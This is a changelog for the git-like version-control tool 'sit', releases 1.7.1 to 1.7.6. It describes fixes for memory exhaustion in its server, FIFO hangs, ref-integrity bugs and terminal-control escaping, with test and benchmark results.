- **A FIFO where a repo file was expected hung the reader (R11)** — `.git/HEAD`, an `.idx`, a loose object, `.sit/config`. `sf_exists`, read-only `sf_open`, `read_file_heap` and the git readers open only regular files (and `sf_exists` directories).
- **Two readers disagreed on a commit's tree (R12 / X4).** HEAD's tree came from the first `tree` line, everything else from the last, so a pushed commit with two checked out one tree and diffed against the other. One rule now, git's: `tree` on line 1, once, parents straight after. Anything else is refused by every reader, by `fetch` and by `sit serve`, and `fsck` counts it bad (so `--prune` refuses while it is reachable).

### Fixed — LOW

- `sit add` refuses a path beyond a symlinked directory, and a symlink (L14; sit has no symlink entries yet).
- Worktree names, diff headers, diffstat, `add` / `rm` / `mv` / branch / tag echoes and `verify-tag`'s signed name print display-safe (L16, R13).
- `branch -D x` no longer creates `-D`; `tag -f`, `commit --amend` and `checkout -b -x` are refused as unknown options; `merge` takes `-S` anywhere and refuses unknown trailing options, still accepting and ignoring `-m <msg>` (L17).
- An empty tree can be built: reverting a root commit works (L18).
- `sf_rename` resolves both paths against the repo root (K1). The http refs parser's one-byte overread is closed (N7).

### Changed — closeout

- **One inflate (`obj_inflate_fl`)** for read_object, the wire walkers, the http reader, serve's reusable buffer, the loose-object migration and git loose objects (R10, above).
- **`read_file_fl`**, a freelist twin of `read_file_heap`; `read_file_heap` fails on a read error instead of returning the first part of the file.
- **`cyrius audit` passes again.** It had regressed during 1.7.x: `tests/sit.tcyr` was no longer canonically formatted, six long test lines lacked `#skip-lint`, and six test and probe functions had no doc comment. All fixed, plus this release's own.
- **The `copy-objects-100` benchmark copies real objects.** It stored random bytes under 16 made-up ids, which verification now refuses, so it measured a refusal. It now stores real zlib blobs under their true ids and measures the verified copy: 379.9 µs per object on this host.
- **Dead code:** `index_remove_path` is removed (its callers now use `_index_delete_row` / `index_rename_path`). The floor unreachable from `main` is the 1.6.4 one — the public `sit_*` API and its helpers (`_status_push`, `_blob_differs_from_file`, `tree_find_release`, `_git_pack_forget_last`), the `build_*commit` wrappers, the `delta.cyr` generator, `sf_mkdir` / `sf_stat` / `sf_read_all` — plus the test-facing `is_ignored` and `_git_apply_delta`.
- `cyrius lint` is clean across `src/`.

### Deferred

- **git-mode status on executable files, symlinks, submodules and alternates (R2)** → 1.11.0, with `.git/` CLI parity: it needs mode-aware tree entries through the read path.
- **A second repo opened in one process reuses the first's object store handle and pack mappings (R6)** → 1.10.0, serving many repos. The new last-pack cache is reset per `sit_repo_open`, so 1.7.6 adds no exposure.

### Upstream

- **patra:** `tbl_insert`, `tbl_delete`, `btree_insert` and `_bt_push_up` ignore `page_write`'s return; in autocommit a statement then reports `PATRA_OK` (L12). Already on patra's own roadmap (found there at 1.16.2).
- **sankoch:** `br_init`'s 32 B per inflate, carried from 1.7.5. On sit's roadmap; not yet filed on sankoch's.

### Performance — what the fixes cost

DCE builds, each child's CPU time, minimum of 15 alternating runs; the host was saturated (load 12–24 on 16 cores), so the standard tables are not published. Snapshot: [`docs/benchmarks/2026-10-19-v1.7.6.md`](docs/benchmarks/2026-10-19-v1.7.6.md).

| operation | 1.7.5 | 1.7.6 | Δ |
|---|---:|---:|---:|
| `add` ×100, one file each | 135.1 ms | 162.4 ms | +20.2% |
| `clone`, 100 commits (file://) | 78.8 ms | 90.3 ms | +14.5% |
| `status`, 200 files | 9.6 ms | 10.1 ms | +5.3% |
| `commit` | 2.4 ms | 2.4 ms | +2.7% |
| `log --oneline`, 300 commits | 48.5 ms | 49.1 ms | +1.4% |
| `checkout` of 100 changed files, there and back | 123.8 ms | 122.9 ms | -0.7% |
| `fsck`, 100 commits | 93.8 ms | 88.8 ms | -5.3% |

- `add` pays for its index transaction (L12): ~0.27 ms of CPU and ~0.7 ms of wall per file.
- `clone` pays for verification (N1): one SHA-256 pass over what it receives.
- `commit` pays ~0.4 ms of wall for the fsync'd ref rename (L5); `status` a stat per path (R11).

### Tests

- **Unit, 543 → 566:** `test_176_pure` — header order, frame sizing, `obj_inflate_fl` on a 1000:1 object, the refs-parser bound, one-pass reflog lines, `_pack_copy` at every tail length, option-shaped names, `alloc_or_die(0)`. The 1.6.4 assertion that an end-touching insert is disjoint now asserts the overlap.
- **Integration, 349 → 424.** Section 31 (N2, N3, N5), 32 (N1, through `swap_proxy.py`, which forwards to a real `sit serve` and swaps one object), 33 (L1–L18, R11, R12) and 34 (R1 / R9 through `api_heap_probe.cyr`, built from the shipped `dist/sit-read.cyr`; R7). `deep_pack.py` gains R3, R4, R5 and R11 cases.
- **Fuzz, 18 → 20 targets:** `fuzz_obj_inflate` (real objects of every compression ratio, then corrupted) and `fuzz_http_refs` (truncated and mutated bodies over a poisoned tail). No crashes.
- **Poison A/B:** the full integration suite against two poisoned builds. No redzone fired; every assertion passes under both except section 27's two RSS-growth bounds, which measure the memory reuse poison's quarantine turns off.
- **Other targets and downstream.** The aarch64 build passes `deep_pack.py` under qemu — all 16 cases, so the unaligned word-wise delta copy is exercised there too — and `--agnos` builds. owl (cyrius 6.6.2, 7/7 of its tests) and thoth (6.6.6) build against the new `dist/sit-read.cyr`.

## [1.7.5] — 2026-10-19 — git read mode keeps nothing per object read; `sit serve`'s fast-forward check keeps nothing per push

The residuals 1.7.4 measured and left on the roadmap. There is no new surface, and the toolchain stays at cyrius 6.7.15. What both paths still keep is sankoch's, 32 bytes per inflate, now an exact upstream ask (below).

### Security — `sit serve`'s fast-forward check kept every commit it walked (HIGH)

A ref push to `sit serve` runs `is_ancestor_in_db`, which walks the pushed tip's history looking for the current tip. Each commit it read stayed on the global heap: the inflated object (4 KiB at least), its compressed copy, the parsed tree / parent / author strings, and the queue and seen-set growth. That is about 4.5 KB per commit, on every push, refused or accepted.

Without `--require-auth`, which is the default, any client that can reach the port can push. A client can push a long chain once and then send non-fast-forward ref updates at will, each one walking the whole chain.

Measured through `serve_handle_request` on a 2,000-commit history:

| ref push | 1.7.4 | 1.7.5 |
|---|---:|---:|
| refused (the pushed commit is the tip's parent: walks 1,999 commits) | 9,072,032 B | 63,968 B |
| accepted (fast-forward from the root: walks 1,999 commits, writes the ref) | 9,073,864 B | 63,968 B |
| no-op (the ref already names the commit) | 152 B | 0 B |

The 63,968 B left is exactly 1,999 inflates × 32 B, sankoch's (below). The fix:
- **The walk runs on an arena rewound at the start of each walk.** The arena keeps its chunks, so the server settles at its longest walk instead of growing with every push.
- **Commits inflate into one reused freelist buffer** (`_db_object_inflate_reuse`), with the same 4× / 16 MiB-retry sizing as `db_object_read_both`.
- **One commit parser, two allocation modes.** `parse_commit_body_a` and `parse_author_line_a` draw their strings and the parents vec from a given allocator; `parse_commit_body` / `parse_author_line` are the global-heap forms, unchanged to their callers. A unit group checks that the two agree field by field and that the arena form allocates nothing outside the arena. A differential leg in `fuzz_parse_commit_body` compares them on 200,000 inputs.
- **The ref-write helpers build their paths on the stack.** `read_head_ref_path_a` reads HEAD into a stack buffer, bounded at 1,024 bytes; a longer HEAD fails validation either way, since no name over 255 bytes is valid. `ensure_parent_dirs`, `_sf_parent_symlink`, `sf_write_all` and `ensure_dir` use one segment buffer and `_sf_abs` (sit_abs into a stack buffer, on the heap past PATH_MAX as before), where they took a heap copy per path segment. The E1 symlink checks are unchanged in order and effect; only where the bytes live changed, which also saves a heap copy per file on every CLI write.

### Fixed — git read mode keeps nothing of sit's per object read

`.git/` read mode runs in-process for owl and thoth, on a heap with no free. After 1.7.4 a read still kept:
- **For a packed object:** `_git_pack_locate` listed `.git/objects/pack` through `sf_dir_list` (a vec and a `Str` per entry) and `alloc`'d each `.idx` / `.pack` path, on every lookup. It now lists with `dir_list_into` into freelist buffers freed before it returns, and builds the paths on the stack. The listing is still redone per lookup on purpose: a long-lived consumer must see packs a later `git gc` writes.
- **For a loose object:** `_git_read_loose` read the file through `read_file_heap`, keeping the compressed bytes and its joined path, and, when the inflate retried at 16 MiB, the first inflate buffer too. The file now goes into a freelist buffer freed once inflated, the failed buffer is freed, and the path is built on the stack.
- **The repo-root join.** `sit_abs_into` (util.cyr) is sit_abs into a caller's buffer. `sit_abs`, `sit_abs_a` and it share one rule (`_sit_abs_len` / `_sit_abs_fill`).

Bytes kept on the global heap per read, beyond the inflated object itself (which is the caller's in both versions, and on the freelist since this release), measured in-process through `read_object`:

| repo | 1.7.4 | 1.7.5 |
|---|---:|---:|
| packed (320 blobs, depth-50 chains) | 672 B (1,048 with a repo root set) | 0 B |
| loose, small files | 56 B (208 with a repo root set) | 0 B |
| loose, 190 KB text files | ~68,700 B | 0 B |

Each read also keeps sankoch's 32 B per inflate: 32 B for a loose object, about 1 KB for a packed object at that repo's average chain depth of 33.

### Upstream — sankoch's `br_init` keeps 32 B per inflate

`br_init` (`lib/sankoch.cyr`, sankoch 2.8.7 at cyrius 6.7.15) takes its 32-byte bit reader from `_sankoch_alloc` on every inflate and never frees it. It is now everything `sit serve`'s push path and git read mode still keep. A stack reader in the two decoders that own its lifetime would close it. Filed on the roadmap's upstream asks with the location.

### Tests

- **Unit, 514 → 543:** the `parse_commit_body_a` group. It covers a root commit, one parent, a merge's two parents in order, and a tree-less body that is still refused, each identical on an arena and keeping nothing on the global heap.
- **Fuzz:** `fuzz_parse_commit_body` gains its arena-vs-global differential leg. Still 18 targets; the poison A/B output is identical.
- **Integration, 341 → 349.** Two new probes are built from the shipped bundles, as `git_probe` is.
  - **Section 29**, `read_heap_probe.cyr` against `dist/sit-read.cyr`, which is what owl and thoth link. A loose read and an undeltified packed read are bounded at 32 B, and a pack lookup at 0. 1.7.4 keeps 4,196 / 704 / 672 B there.
  - **Section 30**, `serve_push_probe.cyr` against `dist/sit.cyr`. A refused and an accepted ref push over 300 commits are bounded at 9,600 B, sankoch's 32 B per commit walked; 1.7.4 keeps about 1.3 MB each. The section also checks that the accepted push landed.
- **Other targets and downstream.** The aarch64 build passes `deep_pack.py` under qemu, and `--agnos` builds, DCE included. owl (cyrius 6.6.2) and thoth (6.6.6) build against the new `dist/sit-read.cyr`.

**Benchmarks** ([`docs/benchmarks/2026-10-19-v1.7.5.md`](docs/benchmarks/2026-10-19-v1.7.5.md)): the memory numbers are above. The host was saturated by other builds while this was cut (load 18–40 on 16 cores), so the standard micro and head-to-head tables were not comparable and are not published; they are owed on a quiet host. The changed paths were compared instead by each run's own CPU time, minimum of 20 alternating runs. All four are flat: `log` over 2,000 commits 315.8 → 318.2 ms, `checkout` of 500 files and back 559.6 → 557.0 ms, 320 in-process packed reads 1025.3 → 1032.9 ms, 24 ref pushes over 2,000 commits 4052.7 → 3979.7 ms. Wall-clock runs had shown 5–10% against 1.7.5 in every case; that was time spent preempted.

## [1.7.4] — 2026-10-19 — resource bounds: `sit serve` keeps nothing per request; git read mode past 64 MiB and depth 64

The 1.7.4 slot: the two resource bounds the 2026-10-19 audit ([`docs/audit/2026-10-19-audit.md`](docs/audit/2026-10-19-audit.md)) left open, C1's residual and D6. Working on C1 turned up a larger leak on the `--tls` path. There is no new surface, and the toolchain stays at cyrius 6.7.15.

### Fixed — `sit serve` keeps nothing per request (audit C1 residual)

sit's global heap is a bump allocator with no free, and `sit serve` runs until it is killed. 1.6.4 moved the large per-request buffers to the freelist. The small ones stayed on the bump heap, and stayed for good: the parsed method and path, the response head, the JSON bodies, and the refs walk.

Every request now allocates in an arena that `serve_handle_request` rewinds before routing:
- sandhi's `_a` forms parse the request and build the response.
- `GET /refs` lists each directory with `dir_list_into` into arena buffers and reads each ref file through a stack buffer. It used `dir_walk`, which keeps a `Str`, a vec slot and a joined path per entry. Bodies are byte-identical to 1.7.3, nested refs included.
- The push handlers build their paths in the arena. A pushed object's hash is compared as a raw digest on the stack, not as `hash_data`'s heap-allocated hex.
- `Content-Length` is parsed over the arena (`_serve_content_length`), because `sandhi_server_content_length` allocates on every call and has no `_a` form. It is the same strict parse. The unit suite and a 200,000-round fuzz target compare the two on every input.
- `db_object_has` takes its SQL buffer from the freelist, as `db_object_read_raw` has since 1.6.4.
- `sit_abs_a` (util.cyr) is `sit_abs` with the joined path drawn from a given allocator. `sit_abs` itself is `sit_abs_a(0, ·)`, so there is still one prefix rule.

Bytes kept on the global heap per request, measured by calling the handler directly:

| request | 1.7.3 | 1.7.4 |
|---|---:|---:|
| `GET /sit/v1/refs` (two refs; more per ref) | 3,528 | 0 |
| `GET /sit/v1/capabilities` | 704 | 0 |
| `GET /sit/v1/objects/<id>` | 472 | 0 |
| the same, not found | 272 | 0 |
| `POST /sit/v1/want` | 368 | 0 |
| an unknown path | 192 | 0 |
| `POST /sit/v1/objects/<id>` (push) | 384 | 32 |
| `POST /sit/v1/refs/<name>` (push, no-op) | 1,056 | 152 |

Against a live server, 5,000 requests to each of the six read endpoints took RSS from 4.9 to 38.1 MB on 1.7.3. On 1.7.4 it went from 6.9 to 7.2 MB.

What remains is on the push path, in code this release did not reach:
- the shared helpers a ref push calls (`read_head_ref_path`, `ensure_parent_dirs`, `sf_write_all`, and `is_ancestor_in_db`'s walk on the fast-forward check)
- 32 B that sankoch's `zlib_decompress` keeps per call
- about 8 B that sandhi's own accept loop keeps for each request with a body

The last two are upstream asks (roadmap).

### Security — `sit serve --tls` kept ~77 KB per connection (HIGH)

The `--tls` loop built each connection's TLS context with `tls_native_new_server`, on the global heap: the context, the handshake, the transcript, the key schedule and the record buffers. All of it was kept after the connection closed. 1,000 handshakes took RSS from 7.9 to 83.6 MB. Any client that can reach the port can do this without authenticating, and since 1.6.0 `--tls` is the mode for routable interfaces.

Each connection now builds its TLS state with `tls_native_new_server_in` in an arena that is rewound at the next accept. 1,000 connections: 7.2 → 7.2 MB. 5,000 keep-alive requests on one connection: flat.

### Fixed — git read mode reads packs over 64 MiB and delta chains deeper than 64 (audit D6, MEDIUM)

Either limit made objects read as missing, so `sit_repo_status` reported a clean file as modified or untracked. That was confidently wrong, and it ran in-process for owl and thoth.
- **Pack size.** Each `.idx` and `.pack` is now mapped read-only (`mmap_file_ro`) rather than read onto the heap through `read_file_heap`'s 64 MiB cap. A mapping costs no heap at any size. Where mmap is unavailable (agnos) the file is read as before. `mmap` comes into the read bundle through `freelist.cyr`'s own include, at owl's 6.6.2 pin as well, so consumers list nothing new.
- **Chain depth.** Delta chains resolve iteratively up to git's own ceiling of 4095; the recursion stopped at 64.
  - The walk goes down to the base first. An OFS_DELTA steps back in the same pack. A REF_DELTA's base is found by id, loose or in any pack, through the new `_git_pack_locate`.
  - The deltas are then applied upward. An OFS chain cannot loop, and a REF cycle stops at the bound.
- **Memory.** The recursion kept every level of every chain on the bump heap. The resolver now reuses two freelist result buffers and one delta buffer per read: `_git_apply_delta_into` writes into a caller's buffer, and `_git_apply_delta` is the allocating wrapper. Reading all 320 blobs of a depth-50 repo in-process:

  | | 1.7.3 | 1.7.4 |
  |---|---:|---:|
  | time | 455–462 ms | 459–463 ms |
  | bump heap kept | 220 MB | 568 KB |

  A first version took a fresh freelist block per step and was 28% slower, because every block over 4 KiB is its own mapping.
- **No base cache.** git stores the newest version of an object whole, and the read API reads each file's HEAD blob once. A cache would only pay for walks over many versions of one file, which git mode does not do before the 1.11.0 CLI parity.

### Fixed in passing (LOW)

- **`GET /refs` no longer blocks on a FIFO.** A FIFO under `.sit/refs/`, or a symlink to one, was opened for reading, and the single-threaded server blocked until a writer appeared. Only regular files, and symlinks to them, are read now.
- **The ref-push symlink guard checks the right file.** S-04's `path_is_symlink` was handed the repo-relative path. With the served repo anywhere but the cwd, it looked at the wrong file. `sf_write_all` already refused to write through a symlink, so nothing was written through one.

### Tests

- **Unit, 464 → 514.**
  - A serve group: the `Content-Length` differential against sandhi, the ref-file reader's edges, and the refs walk on a fixture repo (nested refs, symlinks, invalid names).
  - An exact assertion that 150 requests leave the global heap where it was. With the arena rewind removed, it fails with 1.26 MB kept.
  - The delta-into group.
- **Fuzz, 16 → 18 targets:**
  - `serve_content_length`: 200,000 rounds against sandhi. With the trailing-junk check removed, it reports a disagreement.
  - `pack_obj`: 50,000 rounds of real OFS_DELTA chains up to 90 deep, mutated three rounds in four. With the depth bound put back to 64, it fails on a valid chain.
  - The poison A/B output is identical.
- **Integration, 324 → 341:**
  - Section 27: RSS bounds for 3,000 `GET /refs` and 300 TLS handshakes, and the FIFO cases, using the new `serve_load.py`.
  - Section 28: `deep_pack.py`, 11 cases.
    - chains of 100 and 4095, and 4096, which is refused
    - a REF_DELTA chain crossing two packs, a mixed chain, and a REF cycle
    - a 75 MiB pack
    - a real `git repack --depth=300` repo whose 237 blobs deeper than 64 all match `git cat-file`

    9 of its cases fail on 1.7.3; the two refusals pass on both.
- **Other targets and downstream.** The aarch64 build passes `deep_pack.py` under qemu. `--agnos` builds, DCE included. owl (cyrius 6.6.2) and thoth (6.6.6) build against the new `dist/sit-read.cyr`.

**Benchmarks** ([`docs/benchmarks/2026-10-19-v1.7.4.md`](docs/benchmarks/2026-10-19-v1.7.4.md)): the serve and read-mode numbers are above. Every micro and head-to-head row is flat against 1.7.3: `log-100commits` 9.44 → 9.14 ms, `clone-100commits` 62.00 → 62.21 ms, `zlib-decompress-65536B` 335.57 → 336.11 µs.

## [1.7.3] — 2026-10-19 — rebase and describe walk every parent; nested ref names

The 1.7.3 slot: the two history-walk findings the 2026-10-19 audit ([`docs/audit/2026-10-19-audit.md`](docs/audit/2026-10-19-audit.md)) deferred, A8 and E14. There is no new surface, and the toolchain stays at cyrius 6.7.15.

### Fixed — `rebase` replays `upstream..branch` over every parent (audit A8, MEDIUM)

`_rebase_pending` followed first parents from the branch tip until it met the merge base. When upstream had been merged into the branch, that base was reachable only through the merge's second parent. The walk never met it, and the rebase replayed everything down to the root: upstream's own commits, the merges, and the root commit.

The set is now git's default `upstream..HEAD`:
- every commit reachable from the tip, over all parents, that upstream does not already have
- merge commits dropped, as git drops them: the branch-only commits they brought in are in the set themselves, and what they brought from upstream is already on upstream
- replayed oldest-first in topological order, each commit after all of its parents, with a first-parent line kept together

Repro: a branch that merged upstream, then merged a topic branch, while upstream later edited a file one of its earlier commits created.

| | 1.7.2 | 1.7.3 |
|---|---|---|
| commits queued | 6 (the root and both merges among them) | 4 |
| outcome | stops on a `u.txt` conflict, replaying upstream's own change against its newer one | completes; history `F3 T1 F2 F1 U2 U1 B`, every file at its final content |

The walk no longer calls `find_merge_base`. It collects upstream's ancestry once (the same full-DAG walk `find_merge_base` made of one side), so the cost is unchanged: 154 → 151 ms for a 3-commit branch on a 2,000-commit history.

### Fixed — `describe` counts every parent, breaks ties the same way every run, and sees nested tags (audit E14)

- **The count is git's documented one.** The number is the commits in `<tag>..<commit>`, and the tag with the fewest wins. `describe` used to take the first tag on the first-parent chain and count first-parent steps. A merge's second parent was invisible: its commits went uncounted, and a tag reachable only through it was never found.
  - The rule is computed exactly. One walk collects the commit's ancestry. One topological pass then propagates a bit per candidate tag (the nearest 62) to its ancestors, so each tag's count is that ancestry minus the tag's own.
  - On six shapes the result equals `git describe --tags` once commits carry distinct timestamps. git's implementation approximates the rule with a commit-date-ordered walk: with every commit in the same second it prints `zz-near-9` where its own `git rev-list --count release/v3..HEAD` is 4. sit prints `release/v3-4`, and does not depend on timestamps.
- **Ties are fixed.** Two tags on one commit used to resolve by directory-listing order. Now an annotated tag wins over a lightweight one (git's preference), then the smaller name.
- **Nested tags count.** Tag names come from the whole `refs/tags` tree. `release/v1` was a directory `describe` skipped.
- **The common case stays as cheap as before.** Along a chain of single-parent commits, the first tagged commit wins outright, since everything past it is its own ancestry, so `describe` reads only the commits up to it: 2 ms in 1.7.2, 1 ms in 1.7.3, on a 2,000-commit linear history.
  - Through a merge, the exact count needs the whole ancestry: 151 ms on 2,000 commits. 1.7.2 answered in 2 ms but undercounted, `near-11` for the true `near-12`.
  - The per-commit cost is the object read every history walk pays (`find_merge_base` too). A commit-parent cache is now on the roadmap.

### Fixed — nested ref names list in full and delete cleanly

`sit tag` and `sit branch` listed one directory level, so `release/v1` listed as `release` and `feature/x` as `feature`.
- **Listings recurse.** A shared `ref_names_under` reads the whole `refs/tags` / `refs/heads` tree, sorted, by full name. `describe` uses it too. `fsck`'s root walk always recursed, so nested refs were never at risk of being pruned.
- **Deletes prune.** `tag -d` and `branch -d` remove the directories a nested ref leaves empty, including the branch's reflog directory, and never remove `refs/heads` / `refs/tags` themselves. An empty `feature/` used to block a later branch named `feature`, as it does in git.

### Tests

- **Integration, 310 → 324.** Section 26 covers:
  - the A8 rebase
  - six `describe` shapes: linear, a merge's second parent, a tag only a second parent reaches, annotated over lightweight, nested, and fewest-commits over nearer-looking
  - nested listing and deletion

  13 of its 14 assertions fail on the 1.7.2 build. The linear-history control passes on both, as it should.
- **Unit:** 464, unchanged. The walks read the object store, so they are tested end to end.

**Benchmarks** ([`docs/benchmarks/2026-10-19-v1.7.3.md`](docs/benchmarks/2026-10-19-v1.7.3.md)): `describe` and `rebase` as above. Every micro and head-to-head row is flat against 1.7.2: `log-100commits` 9.30 → 9.35 ms, `clone-100commits` 60.60 → 61.58 ms, `lcs-diff-1000x1000` 30.84 → 31.02 ms.

## [1.7.2] — 2026-10-19 — holes in a source's closure refused; ssh read deadline; add ignore scoping; no-newline marker; C1 / bidi escaping

The 1.7.2 slot. It finishes 1.7.1's storage sweep and fixes four LOW findings the 2026-10-19 audit ([`docs/audit/2026-10-19-audit.md`](docs/audit/2026-10-19-audit.md)) deferred: C10, B13, B14 and E10. There is no new surface, and the toolchain stays at cyrius 6.7.15.

### Fixed — fetch / push refuse a source whose closure has a hole (data integrity)

1.7.1 made a refused insert or commit fatal. A read miss was still skipped. When the source could not produce an object (a corrupt source repo, or an HTTP / ssh GET that failed after the batch prefetch), `copy_objects` dropped it, and fetch / push moved the ref onto an incomplete closure.

Now the copy stops and names the object (`sit: the source cannot produce object <id>`), and no ref moves. The one exception is an object the destination already holds: then nothing is missing, and the fetch succeeds. Fetch and push then say `fetch incomplete; remote-tracking ref not updated` / `push incomplete; remote ref not updated`; the line before names the cause.

Repro: a source holding a commit and its tree but not their blobs. New `tests/integration/plant_loose.py` copies chosen objects between repos as loose files, because nothing in the CLI can build such a repo. 1.7.1 reports "2 new objects" and writes `origin/main`; 1.7.2 refuses, and the same holds for a push from that repo.

### Fixed — the v0.1 plaintext-index migration is all or nothing

`index_migrate_from_plaintext` ignored each `patra_insert_row` and deleted `.sit/index` anyway, so a refused row lost that staged entry. Now:

- **The rows share one transaction.** Any refusal rolls it back and keeps `.sit/index` for the next open. Rows are inserted with or-ignore, so a retry does not duplicate paths, and an entry staged since then wins over the legacy row.
- **An unfinished migration withholds the index.** `commit` refuses instead of recording the unmigrated files as deleted.
- **`fsck --prune` refuses while an index on disk cannot be opened.** It used to read that as "nothing staged" and delete every blob only the index referenced. This is a new tripwire beside the corrupt-roots ones, and it covers a corrupt `index.patra` too. Plain `fsck` warns.
- **Rows no index can hold are dropped with a count:** a path over the 255-byte column, an empty path, or a non-hex id. They would otherwise be refused on every retry and wedge the migration.

Repro: 3,000 legacy entries under a 256 KiB file-size limit.

| | 1.7.1 | 1.7.2 |
|---|---|---|
| `.sit/index` after the limited open | deleted | kept |
| `commit` while limited | succeeds with 182 of the 3,000 entries | refused |
| `fsck --prune` while limited | runs | refused |
| next unlimited open | 182 entries | all 3,000 |

### Fixed — the last unchecked patra statuses

- **`patra_init`** reports a refused allocation since patra 1.16.1. All three openers (`object_db_open`, `index_db_open`, `remote_objects_open`) now fail instead of carrying on.
- **`fsck --prune`'s closing `patra_flush`** is checked. Since patra 1.16.2 a failed fdatasync is reported and sticks to the handle, so this one flush answers for every DELETE. A failure now exits 1 with "the pruning may not be durable".

Neither is exercised by a test: they need a refused allocation or a failing fdatasync.

### Fixed — the ssh transport has a read deadline (audit C10)

Each read from the ssh pipe now waits at most 30 s for data or the child's hang-up (`fd_wait_ready`), the bound plain http has had since 1.6.4. A stalled remote used to hang sit for good.
- A signal restarts the wait.
- On agnos, which has no poll, the read blocks as before.

The unit test lowers the deadline to 200 ms. Against the 1.7.1 reader the suite hangs until killed (120 s); with 1.7.2 it finishes in 3 s.

### Fixed — `sit add` applies the same ignore rules as `status` (audit B13)

`add` read only the root `.sitignore` and `info/exclude`, and never knew a path's parents were directories. `is_ignored_scoped` now applies the working-tree walk's rules along the path. Each ancestor is tested as a directory against the rules inherited from above it, then adds its own ignore file, scoped to it.

| under these rules | `sit add` path | 1.7.1 | 1.7.2 |
|---|---|---|---|
| `build/` | `build/foo.o` | added | refused |
| `sub/.sitignore`: `*.txt` | `sub/a.txt` | added | refused |
| `deep/.sitignore`: `*.txt` | `deep/er/b.txt` | added | refused |
| root `*.log`, `sub/.sitignore`: `!keep.log` | `sub/keep.log` | refused | added |

`-f` still overrides.

### Fixed — `\ No newline at end of file` (audit B14)

`a\nb` and `a\nb\n` used to split into identical lines. A change that only added or dropped the final newline printed headers and no hunk, and a patch across a file with no final newline did not round-trip.
- **Line records keep the final-newline state.** `split_lines` sets a flag bit in the last line's length word when the file does not end in `\n`, and a last line without a newline no longer equals the same text with one. Consumers keep reading records through `line_ptr` / `line_len`, the accessors ADR 0009 binds, which return what they always did. Only a raw read of the length word would now see the flag. `line_no_eol` stays internal. A first cut used a separate third field and cost the LCS inner loop 10–13%. With the flag in the length word, `lines_equal` checks both with one compare (see Benchmarks).
- **`diff` and `show` print the marker.** Output matches `git diff` byte for byte on five shapes (add, drop, an edit to an unterminated last line, an append to one, one kept as context), and the patch applies back exactly with `git apply`.
- **Merge and blame see the same.** A change that only adds or drops the final newline is a change to the last line, as in git. Merge output still ends every line in `\n`, as before.

### Security — C1 and bidi controls are escaped on output (audit E10)

Bytes ≥ 0x80 passed `write_sanitized` untouched. A UTF-8 C1 control (U+009B is CSI) or a bidi override in a ref name or commit message therefore reached the terminal and library consumers. This is the [CVE-2021-42574](https://nvd.nist.gov/vuln/detail/CVE-2021-42574) "Trojan Source" shape.

New `text_sanitized` decodes UTF-8 and replaces each of these with one `?`:
- a C0 control (except tab), or DEL
- a C1 control, U+0080–U+009F
- a bidi control: U+061C, U+200E / U+200F, U+202A–U+202E, U+2066–U+2069
- a malformed byte (an 8-bit terminal reads a lone 0x9B as CSI)

Well-formed text is kept, including its 0x80–0x9F continuation bytes (`é`, `€`).

Where it applies:
- **`write_sanitized` is built on it,** so every path that already sanitized gets it: ref listings, `config`, idents, `log --graph`.
- **Newly sanitized:** `status`'s "On branch" line, and the message in plain `log` / `show` / `log --oneline`. Those were raw until now.
- **`sit_repo_branch`** (library API) returns the name made safe, since consumers put it straight on screen. A branch name holding these bytes comes back with `?` in their place.

Ref names are not refused, because git allows non-ASCII names. They are stored as given and shown made safe.

### Tests

- **Unit, 425 → 464.**
  - the ssh read deadline: complete, silent, stalled mid-body and hung-up peers
  - final-newline state
  - 19 `text_sanitized` byte cases, at the C1 boundaries and with overlong, surrogate and truncated sequences
- **Fuzz:** `text_sanitized` (100,000 rounds; half drawn from an alphabet of UTF-8 fragments). It checks that the output never grows, holds no unsafe run, and is idempotent. That makes 16 harnesses.
- **Integration, 274 → 310.** Section 25 holds one scenario per fix and is A/B-checked against the 1.7.1 build.

**Benchmarks** (1.7.1 vs 1.7.2, quiet host, [`docs/benchmarks/2026-10-19-v1.7.2.md`](docs/benchmarks/2026-10-19-v1.7.2.md)):

| bench | 1.7.1 | 1.7.2 |
|---|---:|---:|
| lcs-diff-1000x1000 | 34.020 ms | 31.022 ms (−8.8%) |
| lcs-diff-4000x4000 | 485.017 ms | 430.797 ms (−11.2%) |
| `diff-edit` vs git | 11.93 ms | 11.31 ms (−5.2%) |
| `log-100commits` vs git | 9.31 ms | 9.39 ms |
| copy-objects-100 | 162.02 µs | 162.30 µs |

The diff win comes from the line-record encoding above. `log` absorbs the UTF-8-aware sanitizer at no measurable cost. Everything else is flat.

## [1.7.1] — 2026-10-19 — cyrius 6.7.15; a refused object write never moves a ref

A toolchain patch. It folds patra 1.16.1–1.16.5, which 1.7.0 flagged as worth taking for their row-loss and fdatasync fixes. Taking them changed what a failed `patra_commit` means, and sit was ignoring that status, so this release also fixes the write paths that relied on it.

### Fixed — a refused object write never moves a ref (data integrity)

Since patra 1.16.2 a failed `patra_commit` rolls back the whole transaction, and a failed fdatasync is `PATRA_ERR_IO` rather than success. sit ignored both:

- **`copy_objects`** (fetch, pull, clone, file:// push) counted objects before the commit and never read its status. fetch / push then wrote the ref, pointing it at objects that were never stored.
- **`write_typed_object`** (add, commit, merge, tag, stash) ignored `patra_insert_row` and returned the hash anyway, so the index or a commit could record an object that does not exist.
- **The loose-object migration** deleted each loose file whether or not its row was inserted. A refused insert destroyed the only copy.

Repro: push a 2 MiB incompressible blob under a 1 MiB file-size limit (`ulimit -f 1024`, SIGXFSZ ignored), so the remote's `objects.patra` cannot grow.

| build | push says | remote ref | remote `fsck` |
|---|---|---|---|
| 1.7.0 (patra 1.16.0) | pushed, 6 new objects | moved | 3 unreadable objects |
| 1.7.0 source on 6.7.15 (patra 1.16.2) | pushed, 5 new objects | moved | the commit is missing |
| 1.7.1 | `failed to store objects in the remote; remote ref not updated`, exit 1 | not created | clean |

Now:
- **A refused insert or commit fails `copy_objects` (-1), and fetch / push stop before any ref moves.** The same push succeeds once space allows and lands whole.
- **A refused BEGIN is not a failure.** The transaction only batches fsyncs. When patra cannot open a WAL (for example, a read-only `.sit/`), every insert autocommits as it did before, and each one is checked.
- **`write_typed_object` returns 0 on a refused insert.** Every caller already treated 0 as "failed to write object".
- **The loose-object migration deletes a loose file only after its row lands.** It inserts with or-ignore, so a retry after an applied-but-unsynced insert does not duplicate the row.

Integration section 24 (13 assertions) runs push, fetch, add and the migration under the limit, plus the refused-BEGIN push. 9 of its assertions fail on the unfixed source. Three adjacent gaps are slotted for 1.7.2 on the roadmap:
- a source object that cannot be read is still skipped silently
- the v0.1 plaintext-index migration has the same delete-anyway pattern
- `patra_init` and prune's `patra_flush` statuses are unchecked

